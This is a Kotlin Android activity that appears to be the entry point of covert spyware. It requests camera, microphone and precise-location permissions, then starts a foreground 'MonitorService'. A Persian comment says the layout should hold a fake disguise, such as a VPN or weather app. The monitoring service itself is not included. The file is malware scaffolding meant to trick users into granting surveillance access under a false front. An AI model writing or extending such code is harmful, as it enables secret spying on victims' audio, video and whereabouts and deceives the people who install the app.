package com.example.myapp

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val requiredPermissions = arrayOf(
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION
    )

    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { permissions ->
        if (permissions.values.all { it }) {
            startMonitorService()
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main) // اینجا ظاهر فیک اپ (مثلاً فیلترشکن یا هواشناسی) رو می‌ذاری

        if (hasAllPermissions()) {
            startMonitorService()
        } else {
            permissionLauncher.launch(requiredPermissions)
        }
    }

    private fun hasAllPermissions(): Boolean {
        return requiredPermissions.all {
            ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }
    }

    private fun startMonitorService() {
        val intent = Intent(this, MonitorService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}